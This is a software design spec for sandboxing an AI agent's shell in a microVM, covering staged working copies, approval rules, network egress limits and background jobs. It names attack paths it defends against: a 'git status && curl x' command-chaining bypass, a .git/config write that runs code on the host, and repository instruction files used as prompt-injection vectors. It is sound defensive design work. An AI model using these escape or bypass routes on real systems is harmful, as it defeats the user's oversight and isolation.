# Agent shell and Claude Code parity (single chat and multi-agent)

**Status update 2026-11-19 (v2, revised in place):** the user chose to extend this spec rather than start a new one. Changes: (1) **isolation is a microVM by default** (D2, D19), with Seatbelt kept as a named, weaker, explicitly chosen profile; (2) **staged working copies** replace direct writes to the user's folders (D18, 3.2.4), which also closes the git control-file escape of Phase 0 by construction; (3) **background jobs, interactive terminals, approval modes with rules, and parallel shells** move from deferred to in scope (D14 to D17); (4) the goal is **resumable** (section 10, Appendix A). Everything not named here, including the Phase 0 findings, the X-rows and the no-regression contract, stands. Where v1 text below is specific to Seatbelt it says so (3.2B, 3.6B). Parked-work history: progress rows 484 to 486.

**Status update 2026-11-19:** D7 and D8 are **reversed by the user** (2026-11-19): the exfiltration guard is removed from the app, single chat and multi-agent alike (progress row 510). `web_search`, `web_fetch` and every other outbound tool run with no guard check; project context is still loaded but no longer counts as file content for any guard. `docs/exfiltration-guard.md`, `ExfilGuard`, taint tracking and the guard's settings no longer exist, so references to them below are historical.
**Parked shell work and the guard (2026-11-19):** the parked shell phases' guard dependencies no longer apply: the guard row of 3.3 (network policy `none` exempt from the per-call gate), the `isGuardExempt` / `execIsOffline` predicate in 3.3, the `exfilGate` call in 3.5, X13, the "guard activates" clause of X21, and the D8 line of 5.1. When the shell resumes, `bash` goes through the existing HITL layers only (D3); its network policy stays a sandbox setting, not a guard input.
**Status update 2026-11-17:** Phase 0 and the git control-file decisions are done (rows 484, 485). Phase 1 is partly done (`denyWrite`, `envReplace`, `shellPolicy`); the shell session module is parked. The remaining non-shell work is `specs/agent-parity-part-2.md`; the shell phases stay parked.
**Status:** Decisions confirmed 2026-11-14, ready for `/goal`; written 2026-11-14 from the code at version 3.4.12 (last progress row 483).
**Read first:** `CLAUDE.md`, `progress.md` (every row; rows 484 to 486 and 510 matter most), `specs/agent-parity-part-2.md`, `specs/research/agent-shell-spikes.md`, `src/main/services/shell/shellPolicy.ts`, `src/main/services/sandbox/`, `specs/multi-agent-file-system-access.md` (this spec extends it; sections 0, 3.3, 3.4, 3.5, 3.7, 3.9 and 5 matter most), `specs/builtin-file-system-access.md`, `docs/exfiltration-guard.md` (deleted in row 510; history only), `specs/SANDBOX_ARCHITECTURE_SPEC.html` (sections 04, 07, 08), `specs/MULTI_AGENT_SPEC.html` (sections 03, 06, 07, 10).
**Rules:** TDD (failing test first, every time). No new dependencies **except `microsandbox`, and only after the user approves it at the end of Phase 0b (D19)** (the stack is frozen; `jsdom` and `pdf-parse` are already installed). No keyword or regex heuristics for semantic decisions. Every path decision goes through `pathPolicy.ts`; every grant through `FsGrantStore`. Fail closed. **With the shell setting off, nothing changes** (section 6). The repository is public: no personal machine details (home folder names, usernames, hostnames) in specs, tests, fixtures, docs or screenshots; use `/Users/you/...` or `~/projects/...`.

## Why this exists

The agent can read, search and edit files but cannot run anything, so it can never verify its own work (edit, run, read the failure, fix). An external review (kept at `specs/research/agent-gap-review-2026-11-14.md`) listed ten gaps. Every claim in it was checked against the code on 2026-11-14; section 0 records what held and what did not. The one structural fact: the app already owns a hardened sandbox (`SandboxService` over `SrtBackend`), but its only consumer that returns anything is a chart renderer. The work is wiring plus a new threat model, not a new sandbox. *(v2: the default boundary is now a new microVM backend, so it is also a new sandbox; the Seatbelt wiring is retained as the explicit "Run directly on the Mac" profile.)*

---

## Decisions (confirmed 2026-11-14; revised 2026-11-19 where marked)

| # | Decision | Why |
|---|---|---|
| D1 | **One general shell tool family, `bash`, with a persistent session per scope** (a chat; or one agent of a run), **plus background jobs (D14) and interactive terminals (D15).** Not `run_python`, not an allowlisted command runner. Python, `node`, `npm`, `vitest`, `tsc`, `git`, `jq` and the user's scripts all work through it. *(Extended 2026-11-19.)* | Full bash with persistent state was chosen on 2026-11-14; v2 adds the capabilities Claude Code, Codex and OpenCode have that were deferred. |
| D2 | **Isolation is a microVM by default (D19).** The guest has its own kernel, never mounts the user's real folders (D18), has egress denied unless allowed, a replaced environment and no credentials. **Seatbelt (srt) is a named, weaker profile, "Run directly on the Mac"**, chosen explicitly per chat or run; it is never an automatic fallback: if the VM is unavailable the shell is unavailable and Settings says why. Nothing weaker than Seatbelt exists. *(Revised 2026-11-19; was: Seatbelt and nothing weaker.)* | Security is the top priority (user, 2026-11-19). A VM is a hardware boundary; Seatbelt is a policy on the host kernel. Fail closed. |
| D3 | **Off by default, opt-in in Settings; four approval modes (D16); the default asks for every command.** Each `bash` call goes through the existing HITL layers and the rules engine (3.3); the dialog shows the full command, working folder, network policy, isolation and (in runs) the agent. *(Extended 2026-11-19.)* | The earlier specs excluded shell on purpose. This reverses it deliberately and visibly. Modes follow Codex (isolation axis times approval axis) and Claude Code and OpenCode (deny, ask, allow rules). |
| D4 | **Both surfaces in one pass, one shared service.** `ShellService` (main process) is called by `ChatService` for single chat and by the coordinator bridge for workers. `ChatService.ts` is modified, minimally (the previous spec forbade it; this one cannot). | Chosen: both at once. |
| D5 | **Worker shell scope = the step's declared write set** for what is applied back to the real folders (D18); the agent's private working copy may hold more, and a step that only runs tests or builds needs no `writes` (its outputs stay in its copy and are discarded). Read-only steps get a shell whose changes are never applied. | Reuses D3 of the file-access spec: least agency, and the scheduler already serialises overlapping editors. |
| D6 | **The shell honours the existing file-access consent.** A root granted read-only, or a grant with `askBeforeEdit`, is **never applied back** from the shell (edits there stay with `fs_edit` and its diff dialog); the guest may change its private copy and the result says so. | The shell must not weaken a decision the user already made. |
| D7 | **Reversed by the user 2026-11-19: the exfiltration guard is removed; nothing below applies.** ~~Exfiltration guard stays on.~~ A shell with network policy `none` can send nothing out and is exempt from the per-call gate (a structural test, not a content heuristic). With any network allowed, `bash` is gated like every non-file tool once the chat or agent has received file content. `web_fetch` is always gated. | The lethal trifecta: private data, untrusted content, a way out. |
| D8 | **Reversed by the user 2026-11-19 in its guard part: project context no longer counts as file content (there is no guard). Loading, the cap and the off switch stand.** Project context loading (`CLAUDE.md`, else `AGENTS.md`) from granted folders is on by default and counts as file content received** (the guard activates). Capped at 24,000 characters with a pointer to read the rest. A setting turns it off. | A cloned repo's instruction file is an injection vector; fail closed. |
| D9 | **`web_fetch`** (main process, SSRF-hardened, `jsdom` for HTML, `pdf-parse` for PDF) on both surfaces, on by default, no API key. | Search returns snippets; the agent must be able to follow a link. |
| D10 | **Tool rounds:** when the shell is offered, the default `maxToolRounds` is 30 (was 12) and the allowed maximum is 100 (was 50). Without the shell the defaults stay 12 and 50. The cost estimate and the pre-flight screen reflect it. | Edit-run-fix needs more than 12 rounds. |
| D11 | **Deferred, not in `/goal`:** image and PDF reading in `fs_read` (vision), persisting grants across restarts, publishing guest ports to the host or LAN, secret injection into the guest, a remote or cloud sandbox (E2B), an LLM approval advisor (it may only raise a decision to ask or deny, never lower one; revisit after this ships), terminal-screen emulation for full-screen programs, Windows and Linux hosts. *(Revised 2026-11-19: background processes, terminals and the VM backend moved into scope.)* | Each needs its own threat model or mockup. |
| D12 | **Settings: its own "Shell Tooling" tab** (Option A of `specs/designs/agent-shell-settings-mockups.html`), placed after File System Access, **extended in Phase 8 with approval modes, the rules editor, isolation, resources and caches; the user approves new mockups before any UI code (mockup-first).** The project-instructions toggle lives in File System Access; the `web_fetch` toggle lives in Web Search. *(Extended 2026-11-19.)* | Running code is a different risk from reading and editing files and deserves its own visible switch. |
| D13 | **No "DI" in user-facing text.** New text uses "agents" (e.g. "Let agents run shell commands in a sandbox"). A copy sweep (Phase 8) applies the same wording to the existing renderer UI strings; model-facing prompts are not touched (they are covered by the byte-identical goldens). | The abbreviation reads oddly in settings. |
| D14 | **Background jobs (new).** `bash` with `background: true` starts a job in the same scope and returns a job id at once; `bash_output` reads new output by cursor (optionally waiting); `bash_kill` stops it. At most 4 live jobs per scope, 30 minutes default lifetime, output held in a 1 MB ring per job. Jobs die with their scope. Guest ports are not published to the host. | Dev servers, watchers and long test runs are what Claude Code, Codex and OpenCode agents rely on; the lifecycle must stay bounded. |
| D15 | **Interactive terminals (new, off by default, own switch).** `pty_start`, `pty_write`, `pty_read`, `pty_close` give a pseudo-terminal inside the guest. Output is an ANSI-stripped transcript with a cursor, not a rendered screen. **Typing into a terminal is not shown command by command unless the user chooses so**: the start dialog asks "Show me each input" (default) or "Allow typing into this program". | A terminal running a shell or interpreter turns every input into a command the approval layer cannot see; the choice is structural, not a guess about which programs are interpreters. |
| D16 | **Approval modes and rules (new).** Modes: `ask` (default), `ask-unless-safe`, `auto-in-sandbox` (VM only), plus the existing per-chat bypass-all. Rules are three lists, `deny`, `ask`, `allow`, evaluated **deny, then ask, then allow, first match wins**, matched per simple command by a strict grammar parser; **anything the parser does not accept is never auto-allowed**. Rules come from the user's settings only, never from files in a repository. Rules never widen the sandbox. | Same ordering as Claude Code; per-command patterns as OpenCode; the two-axis split as Codex. The parser rule closes the `git status && curl x` class of bypasses. |
| D17 | **Parallel shells (new).** One VM per scope (a worker's shell is never shared with another agent), a global cap computed from memory, a fair queue, idle shutdown, label-based orphan sweeps at launch and quit. | Agent isolation (X14) is worth more than VM density; the cap and queue keep the machine usable with 8 workers. |
| D18 | **Workspace model (new): staged working copies, applied back by the host.** The guest never mounts the user's real folders. Each scope gets a private copy (copy-on-write clone on APFS) of the granted roots it may use, minus blocked names and guest-only paths. Before each command the host pulls other people's changes in; after each command it **applies** the guest's changes back to the real folders through the file layer: path policy, control-file and blocked-name filters, ledger, journal, per-folder consent, and an apply gate for mass changes. | A VM alone does not stop a guest write to `.git/config` from running code on the host when the user's editor next runs git (Phase 0, spike c13), because the folder is shared. Staging closes it by construction, keeps `.env` and keys out of the guest, and gives exact change records for the journal. |
| D19 | **Backend (new): Microsandbox first, behind the existing seam.** `VmShellBackend` implements a new `ShellBackend` interface over `microsandbox` (libkrun on Apple's Hypervisor.framework, Apache-2.0, beta: pinned exactly, verified by our own tests). Apple's `container` (macOS 26) is the named alternative if Phase 0b finds a stop condition. **DMG-only install is a hard requirement (user, 2026-11-30): a user installs the app from its DMG and nothing else (no brew, CLI, runtime or manual step).** The runtime comes from the package's platform package (`@superradcompany/microsandbox-darwin-arm64`, optional dependencies kept enabled), is unpacked from the app archive and signed, and `MSB_HOME` points inside the app's data folder. The Linux guest image is fetched once, on first enabling the shell, with progress UI and consent (bundling it for offline use is an open choice for the user). **Adding the `microsandbox` dependency needs the user's explicit approval at the end of Phase 0b, after the findings are reported (CLAUDE.md rule 9); the user confirmed on 2026-11-30 that they will decide then.** **Decided by the user 2026-11-30 after Phase 0b:** (a) dependencies approved as an exact-pinned pair at one version, `microsandbox@0.8.3` and `@superradcompany/microsandbox-darwin-arm64@0.8.3` (the second explicitly, since 0.8.1–0.8.3 publish no optionalDependencies), optional dependencies kept enabled in the build, the two always updated together, darwin-arm64 only; (b) the guest image is derived on the user's Mac at first enable from a public base image pinned by digest, patched locally (setuid bits removed, rg and jq added, guest user uid 1000) and verified against our own hash; nothing is hosted by us and no registry of ours is required; if patching cannot remove the setuid bits, stop and report (never the stock image as is, never bundled without asking); (c) `MSB_HOME`'s real data stays in the app's data folder and the engine is given a short symlink (≤ 53 characters) to it, proven by a spike; if the socket path does not accept the symlink, a short folder in the user's home is used instead and reported; (d) DMG-only install stays a hard requirement; the clean-macOS-account install check is a step for the user to run; B4's third-party repository run is skipped and reported not run. | The seam already exists (`MicrosandboxBackend` stub, `executionProfile`); the benchmark gate of `SANDBOX_ARCHITECTURE_SPEC.html` section 14 is run, with numbers, in Phase 0b. **Decided by the user 2026-11-30 after the mockups (U21):** (e) the Seatbelt profile is labelled "Run directly on the Mac" (the copy test is unchanged); (f) packaging is in scope: `build.mac.entitlementsInherit` carries `com.apple.security.hypervisor` so `msb` keeps it when signed, non-darwin binaries (onnxruntime-node's Linux and Windows builds) are excluded so signing succeeds (fixed, not skipped), a packaged-app smoke test boots the VM from the signed build, and `specs/research/clean-account-install-checklist.md` is the user's step; (g) network: the default stays `none`; `registries`, `custom` and `bash_request_network` are hidden (not offered, not selectable) while HTTPS to allowed names fails on the pinned engine, re-tested on every engine pin bump; a new mode **"Public internet"** (`public`, the engine's `public` group, VM only) is offered per chat or run with a warning and a consent dialog, and only because the X24 rows pass under it (host, LAN, loopback and metadata unreachable). |
| D20 | **The goal is resumable (new).** Work is cut into small units with a state file; an interrupted unit is recorded, not retried, reworded or split; independent units continue against a fake backend; a resume prompt continues from the state file (section 10). | Row 486: a safety filter interrupted the session module three times and the work stopped. The fallback is ordering and resumability, never evasion. |

---

## 0. What the review claimed, and what the code says

### 0.1 Verified (2026-11-14)

- Two tool-assembly paths: single chat (`ChatService.ts` near line 1634: web search, ticker, stock chart, `fsToolService.getToolSchemas()`, MCP) and workers (`MultiAgentRunCoordinator.ts` near line 305: `builtin.getToolSchemas()`, `fs.schemas()`, `mcp.getToolSchemasForMultiAgent()`). Worker built-ins are web search and the ticker only (`WorkerBuiltinTools.ts`).
- The sandbox's only text-less consumer: `PythonWorkerService.fallbackRender()` returns `{ success, imageBase64?, error? }`; stdout is the PNG, so any `print()` is discarded.
- No model-facing exec, no `web_fetch`, no project-context loading (`CLAUDE.md` is mentioned only in a comment in `SrtBackend.ts`), no git tool.
- Limits: `READ_MAX_FILE` 20 MB and `GREP_MAX_FILE` 2 MB (`fsOps.ts`), `fs_read` refuses binary files; `MAX_FS_CALLS_PER_AGENT = 80`, `MAX_FS_CALLS_PER_RUN = 400`; sidecar `maxToolRounds` default 12, max 50.
- `MicrosandboxBackend` throws `NOT_IMPLEMENTED` from `run`, `spawnPersistent` and `wrapStdioCommand`, so only the Seatbelt-backed `lightweight` profile works.
- Shell is an explicit non-goal of the file-access spec (section 1), and its section 2 says the app "runs no build or tests". D3 reverses that.

### 0.2 Not as stated, or overstated

- **"No binary read blocks the perf traces."** The traces are text JSON; they exceed `READ_MAX_FILE`, but a shell (`jq`, Python, `head -c`) reads them, so this is solved by D1 and is not a reason to build binary reading. Image and PDF reading is a separate, optional feature (D11).
- **"Python as a tool, not a fence."** Superseded: `python3 - <<'EOF'` works in the shell, in scratch space with no network.
- **"Persistent shell state: `fs_glob` rejects `..`."** Unrelated; `fs_glob`'s refusal is a deliberate path-policy rule and stays.
- **"Your safety infrastructure is better than Claude Code's."** An opinion. The accurate version: the file stack is stricter than Claude Code's permission model; the shell will be gated by the same layers but cannot be stricter than the sandbox under it (section 5.1).
- **Not checked:** `FsGrantStore` being in-memory (it is a stated non-goal to persist grants), and the file sizes of `AGENTS.md` / `CLAUDE.md`.

### 0.3 Facts the design depends on (Phase 0 re-verifies each with a spike)

1. `SrtBackend.spawnPersistent` runs `spawn(command, { shell: true, env: { ...process.env, ...spec.env } })`: **the environment is inherited, not replaced**. A shell tool must not inherit the Electron process's environment, so the backend needs an opt-in `envReplace` option (additive; old callers unchanged).
2. `SandboxRunSpec.command` is documented "fixed, app-controlled shell command - NEVER interpolate LLM output". The shell keeps the letter of that rule: the command is the constant `/bin/bash --noprofile --norc`, and model text only ever travels on stdin. The spirit changes: stdin to bash *is* a shell, so the sandbox, not the quoting, is the boundary. Say this in the code comment.
3. `BASELINE_DENY_READ` already denies `~/.ssh`, `~/.aws`, `~/.npmrc`, `~/.gitconfig`, the Keychains and the app's settings file; Seatbelt read access is otherwise allow-by-default, which is why the shell adds the broader deny in 3.2.
4. The fs worker's spec already uses `denyRead [home]` plus `allowRead [granted folders, app code]` (`SandboxRunSpec.allowRead`); the shell follows that precedent.
5. Persistent callers own their timeouts: `wallClockWatch`, `memoryWatch` and `killProcessTree` are exported from `ResourceGovernor.ts`.
6. `McpServerManager.authorizeWorkerFs`, `requestFsEditPermission` and `_awaitPermissionDialog` are the agent permission layers; `ExfilGuard.isGuardExempt` decided exemptions (removed in row 510); `workerFsTools.ts` is the bridge pattern to copy.

---

## 1. Goals and non-goals

### Goals
1. An agent (single chat, or any worker of a multi-agent run) can run a command, see stdout, stderr and the exit code, and keep its working folder and environment between calls.
2. The agent's loop edit, run, read failure, fix works end to end, including on the project's own tests and typecheck.
3. The shell cannot write outside the folders the user granted (and, for workers, the step's declared write set), cannot read the user's home or other volumes beyond granted folders and the toolchain, cannot reach the network unless the user allowed it, and cannot see the app's secrets.
4. Every command is visible to and approvable by the user, names the agent, and honours block, trust and bypass-all exactly as the file tools do.
5. Changes a run makes through the shell are attributable and revertible (extends the change journal).
6. Agents start every task knowing the project's conventions (D8), and can read a web page by URL (D9).
7. Zero behaviour change with the shell setting off (and, for the two default-on features, only the documented additions).
8. *(v2)* The shell runs in a microVM by default; the user's real folders are never mounted into it; everything that returns to them passes the file layer (D18).
9. *(v2)* Capability on par with Claude Code, Codex and OpenCode for coding work: persistent shell, background jobs and dev servers, interactive terminals, per-command rules and approval modes, parallel agents with their own shells.

### Non-goals
- Publishing guest ports to the host, full-screen terminal programs (screen emulation) and secret injection into the guest (D11). Foreground commands run with stdin from `/dev/null` and must terminate; long-running work uses background jobs (D14) and interactive work uses terminals (D15).
- Deleting or writing outside granted scope, `git push` and anything needing credentials (the shell has none; this is a property, not a feature).
- Docker, a cloud sandbox, or an approval advisor model (D11). The VM backend is in scope (D19).
- Changing the claims verification semantics, the sidecar network policy, or single-chat's existing file tools.

---

## 2. Research (what each choice borrows)

| Source | Borrowed | Not borrowed |
|---|---|---|
| Claude Code (shell, project memory files, `WebFetch`, per-command permission prompts) | One shell tool with a persistent working folder; load the repo's instruction file at start; per-command approval with the command shown | Unscoped filesystem access; trust in the instruction file as safe |
| `specs/multi-agent-file-system-access.md` | Per-agent identity, declared write sets, fair serial execution, block and trust layers, journal and revert (the exfiltration guard it lists has since been removed) | A serial queue as the exclusion mechanism: a shell writes directly, so exclusion comes from the scheduler (overlapping editors are serialised) and from disjoint kernel-enforced write sets |
| `specs/SANDBOX_ARCHITECTURE_SPEC.html` | srt as the enforcement layer, never interpolate model input, violation events | The Docker lifecycle (deferred) |
| `specs/MULTI_AGENT_SPEC.html` section 10 | Streamed `sandbox_output`-style events to the agent lane; HITL for destructive actions | Docker as the isolation unit (section 5.1 explains why this matters) |
| Codex (sandbox modes, approval policies, prefix rules, protected paths) | Two independent axes (isolation and approval); `.git` and agent config stay read-only even inside the writable root; rules that allow, prompt or forbid command prefixes | The host-kernel sandbox as the only boundary |
| Claude Code (permissions, sandboxed Bash) | deny, then ask, then allow, first match wins; rules enforced by the app and never by the model; permissions and sandbox as two layers; content-scoped ask rules still prompt for sandboxed commands | Reading allow rules from settings files inside a repository |
| OpenCode (permissions) | Glob patterns per command; per-agent overrides merged with the global config (there agent rules take precedence; here they may only narrow, 3.3) | Permissive defaults (most permissions default to allow there) |
| Microsandbox and Apple `container` | One microVM per workload with its own kernel; deny-by-default egress that refuses private ranges, loopback, link-local and metadata; secret placeholders (not used in v1) | Treating a beta SDK as a trusted boundary without our own tests (Phase 0b, section 5) |

---

## 3. Design

### 3.1 Tool surface

- `bash` (single chat) and `builtin__bash` (workers): arguments `{ command: string, description: string, timeout_ms?: number, restart?: boolean }`. `description` is one sentence the dialog and the agent lane show. `restart: true` discards the session (cwd, env, shell variables) and starts a fresh shell, and is the model's recovery after a timeout.
- Result text: the exit code, the working folder after the command, then combined stdout and stderr (each command runs as `{ <command> ; } 2>&1`), capped at 30,000 characters (or the provider's tool-result limit if lower: Ollama 12,000): the first 8,000 and last 8,000 with a visible `[... N characters omitted ...]` note.
- `web_fetch` / `builtin__web_fetch`: `{ url: string, max_chars?: number }` (3.8).
- **v2 additions** (same result-text cap and EOS sanitising as `bash`):
  - `bash` gains `background?: boolean`. With it the call returns `{ job_id }` after the command has started and an acceptance line; it never waits (D14).
  - `bash_output` `{ job_id, cursor?, wait_ms? }` returns output since `cursor` (default: since the last read), the job state (`running`, `exited <code>`, `killed`, `timed out`) and the next cursor; `wait_ms` (maximum 30,000) waits for new output or exit. `bash_kill` `{ job_id }`.
  - `pty_start` `{ command, description, cols?, rows? }`, `pty_write` `{ pty_id, input }` (text; control keys as `\u0003`-style escapes), `pty_read` `{ pty_id, cursor?, wait_ms? }`, `pty_close` `{ pty_id }` (D15). Offered only when the terminals switch is on.
  - `bash_request_network` `{ hosts: string[], reason }`: asks the user to allow named hosts for this scope (3.3). Offered when `shellNetworkEscalation` is on (default on).
  - When a job exits, the next result of any shell tool in the scope begins with one line: `[job j2 exited 0 after 41 s]`.
- Offering rules (all must hold): the `shell` setting is on, the **isolation backend the user selected is ready** (the VM image is present and verified and the VM self-test passed, or, for the Seatbelt profile, the sandbox is ready and the user consented, 3.2.3), and (single chat) the model's provider is not in MTPLX lite mode. No folder grant is required: with no grants the shell is a scratch-only computation environment. `bash_output` and `bash_kill` are offered only while at least one job exists; the `pty_*` tools only with the terminals switch on.

### 3.2 Backends, policy and `ShellService`

One **policy**, two **backends**. `shellPolicy.ts` (the single choke point; extended from the committed v1) builds a backend-neutral `ShellPolicy` from the grants, the step's write set, the settings and the scope; each backend translates it. Nothing else builds a spawn spec, a mount list or a network rule.

#### 3.2.1 `ShellPolicy` (neutral)

`{ scope, isolation: 'vm' | 'seatbelt', roots: [{ realPath, access: 'write' | 'read', writeSet?: string[] }], scratch, network: { mode: 'none' | 'registries' | 'custom', hosts: string[] }, env, limits: { cpus, memoryMb, pids, diskMb, commandTimeoutMs, maxJobs, maxPty }, controlFiles (from src/shared/controlFiles.ts), guestOnlyPaths, applyGate, approval: { mode } }`. A policy has a stable hash that every trace event and dialog carries (X37). The v1 Seatbelt translator is the retained design in 3.2B.

#### 3.2.2 The `ShellBackend` seam

A new interface in `src/main/services/shell/ShellBackend.ts`, separate from `SandboxExecutionBackend` (which stays as is for the chart renderer, MCP servers and the file worker): `start(policy) -> ShellHandle`; the handle offers `exec(command, { timeoutMs, signal, onOutput })` (the framed persistent shell of 3.2.5), `startJob`, `readJob`, `killJob`, `openPty`, `applyNetworkGrant(hosts)`, `metrics()`, `stop()` and `kill()`. Implementations: `VmShellBackend` (3.2.3), `SeatbeltShellBackend` (3.2B over `SandboxService.spawnPersistent`) and `FakeShellBackend` (in-memory, deterministic, used by every test that is not about a real boundary; it is also what keeps the rest of the goal moving if a unit is blocked, section 10). `SandboxService` routes `executionProfile` as today; `ShellService` selects the backend from `policy.isolation` and **never** substitutes one for the other.

#### 3.2.3 The VM backend (default; D2, D19)

- **Engine.** `microsandbox` (Node SDK, one microVM per sandbox as a child process of the app, no daemon). Pinned exactly. Loaded lazily with a dynamic import, so with the shell off nothing is loaded, downloaded or booted (section 6). Phase 0b records the exact API names for streaming exec with stdin, terminals, volumes, network policy, labels, snapshots and limits, because the public reference pages for exec, volumes and networking were not verified when this spec was written.
- **Guest image.** One pinned arm64 Linux image (digest, never a moving tag; the digest lives in code and an update is a code change): bash, coreutils, git, ripgrep, jq, curl, Node LTS with npm, Python 3 with pip and venv, a C toolchain, and a pty helper. Read-only root filesystem, writable `tmpfs` for `/tmp` and `$HOME`, non-root user (uid 1000), no `sudo`, setuid binaries stripped at image build. Pulled on first enable with a progress line in Settings; verified against the pinned digest before every boot; a mismatch refuses to start and says so.
- **Mounts.** Only the working copies of 3.2.4 (at `/work/<root name>`) and the scratch folder. Never the home folder, never a granted root itself, never a host socket. The host's environment is not passed; the guest environment is exactly what the policy lists (`PATH`, `HOME=/home/agent`, `TMPDIR=/tmp`, `LANG`, `TERM=dumb`, `CI=1`, `GIT_TERMINAL_PROMPT=0`, `NO_COLOR=1`, and a git identity file with a neutral name).
- **Limits (the guest kernel enforces them, so the macOS process-count problem of row 484 F1 does not apply).** Defaults: 2 CPUs, 1,536 MiB memory for a worker and 2,048 MiB for a single chat, 1,024 processes, 4 GiB disk for the working copy and scratch; Settings can raise memory to 4,096 MiB and CPUs to 4. Per-command wall clock 120 s default, 600 s maximum, enforced by the host (a timeout kills the process group in the guest; if the guest does not answer, the VM is killed and the next call boots a fresh one from the base snapshot).
- **Network.** Deny by default, from the first boot. `registries` allows the npm, PyPI and GitHub HTTPS hosts listed in `shellPolicy.ts`; `custom` allows the user's bare host names; `bash_request_network` adds hosts to one scope. **Always denied, whatever the mode:** loopback, the host machine, private and unique-local ranges, link-local, cloud-metadata addresses, and the app's own local ports (LM Studio, Ollama, the sidecar). DNS goes through the engine's filter and answers only for allowed hosts. TLS interception and secret injection are **off** and unused in v1: no credential ever enters the guest, so `git push` and authenticated installs fail by design.
- **Readiness and self-test.** `shellStatus()` reports `ready` only when: the runtime and image are present and verified, the app binary holding the hypervisor entitlement is signed as required (Phase 0b records which binary and how, including in the packaged build), and a self-test passes in under 5 s: boot, run `true`, prove egress to a sentinel on `127.0.0.1` fails, prove a file written in the guest is not visible outside the working copy, stop. Not ready means no shell tool is offered and Settings shows the reason with every control disabled (as File System Access does).
- **Boot.** Cold boot of the base image ≤ 1.5 s median; every later scope starts from a warm snapshot of the booted base (target ≤ 500 ms), both measured in Phase 0b (section 7). The snapshot holds no user data.
- **Seatbelt as the chosen profile.** The Settings sentence for "Run directly on the Mac" says: "Commands run directly on your Mac inside a restricted profile, not in a virtual machine. Use it only for projects that need macOS tools." Choosing it needs a confirmation dialog **per chat, or per run at pre-flight**, recorded in the trace. `auto-in-sandbox` (D16) is refused on this profile. If the VM is later ready the chat stays on the profile it was started with.

#### 3.2.4 Workspace staging and apply (D18)

**Why it exists.** Phase 0 showed a sandboxed write to `.git/config` running code when an unsandboxed git next touched the folder. A VM that mounts the real folder has exactly the same hole. Staging removes it structurally and gives the journal exact data.

**Clone.** For each root the scope may use (every granted root; a worker's roots follow its step), the host builds a **private working copy** under the app's shell folder (0700, keyed by scope):
- copy-on-write per file on APFS (clone, not byte copy); on a volume without clone support, a byte copy with a 2 GiB cap; over 100,000 files or the cap: refused with a plain message naming the folder and suggesting a subfolder (fail closed, no partial copy);
- **left out**: blocked names (`.env*`, keys and certificates, per `pathPolicy.ts`) and the app's own settings, so a secret in a granted folder never reaches the guest; **`.git` is included** so git works, and its control files (the X23 list) can be changed in the copy but are never applied back; symlinks are copied as symlinks only when relative and resolving inside the same root, otherwise dropped with a note;
- **guest-only paths** (default `node_modules`, `.venv`, `venv`, `__pycache__`, `.tox`, `target`, `.gradle`, `.next/cache`; editable): never copied in (a macOS `node_modules` cannot run on a Linux guest) and never applied back. They live in a **dependency cache volume** keyed by the root's real path and the lockfile hashes, so a second session does not reinstall; capped at 8 GiB total (least recently used first); "Clear caches" in Settings; mounted only into guests for the same root; its contents are never executed on the host.
- A manifest (relative path, size, mtime, mode, sha256 computed lazily) is stored for the real side and the copy side.

**Pull (before every command).** Walk the real side (restricted to directories whose mtime changed, and always the write set); a file changed on the real side since the last sync and **unchanged in the copy** is copied in. Changed on both sides: **the real side wins** (the user or another agent edited it), the copy is overwritten, and the command result begins with `[<file> changed outside the shell; your copy was replaced]`.

**Push = apply (after every command).** Walk the copy (guest-only paths skipped) and compute created, modified and deleted files against the manifest. For each, in this order, and all through `FsToolService`'s file layer as a system actor so the existing rules apply once:
1. **Filters, refused with a plain message and never applied:** a path that is a control file (3.2.1), a blocked name, a path outside the root or containing `..`, an absolute or drive-style name, control characters in the name, a name that differs only by case from a different existing file, a device, socket or FIFO, a hard link, a symlink that is not relative-inside-root, setuid or setgid bits (cleared), a file over 50 MB or a total over 500 MB or 5,000 files per command.
2. **Consent filters:** the root is not in the scope's write access, the file is outside the step's declared write set (workers), the root is read-only or has `askBeforeEdit` (D6): not applied; the result lists them (`[not applied: 3 files in <root> (read-only)]`) and the copy keeps them.
3. **Ledger:** if the real file changed after the last pull, it is not overwritten (the real side wins, as above).
4. **Journal:** pre-images are recorded for every modified and deleted file (3.6), attributed to the agent and the call.
5. **Write** with a temp file and rename in the same folder; mode bits restricted to `0644` or `0755`.
6. **Apply gate:** if one command would delete more than 20 files or 5% of the manifest, or change more than 500 files, **nothing of that command is applied until the user approves** a dialog that lists counts and the first 20 paths; deny leaves the real folder untouched and replaces the copy with the real state. The gate also survives bypass-all (it asks, with the usual 5-minute auto-deny that returns the denial to the agent) and has its thresholds in Settings.

**Cost.** One stat walk each way per command, hashing only on change; budget in section 7. The copy is deleted at scope end except the dependency cache.

**Failure.** Any error before step 5 for a file skips that file and reports it; a crash mid-apply leaves temp files that the next launch sweeps; the real folder is never left half-written within a file (rename).

#### 3.2.5 Session, framing, timeouts, caps

Both backends use the **same** persistent `bash --noprofile --norc` session, nonce-framed protocol, timeout and kill rules, output cap, streaming and call caps described in 3.2B; only where the process lives differs (a guest process over the engine's streaming exec with stdin, or a sandboxed host process). The framing module is pure (`framing.ts`) and is tested without any backend. Model text only ever travels on stdin, never in an argv.

#### 3.2.6 Background jobs (D14)

Each job is its own process group in the same guest as the scope's shell (so it sees the same working copy), started by the session, with stdout and stderr merged into a **1 MB ring buffer** on the host and a monotonically increasing byte cursor. `bash_output` returns up to 30,000 characters after the cursor and says when older output was dropped. Limits: 4 live jobs per scope, 30 minutes default lifetime (Settings, maximum 4 hours), job output counted against the scope's tool-result budget only when read. A job that is still running when the scope ends, the run is aborted, the chat is cancelled or deleted, or the app quits is killed with its tree. A job cannot outlive its VM, and the VM cannot outlive the app (3.2.8). Approval: the dialog at start shows `background`; `bash_output` and `bash_kill` do not prompt. Guest ports are not reachable from the host; the agent checks a server with `curl` from the same guest (network policy `none` still allows the guest's own loopback). Apply runs after the starting command and after every foreground command, so a watcher's file changes arrive like any others.

#### 3.2.7 Interactive terminals (D15)

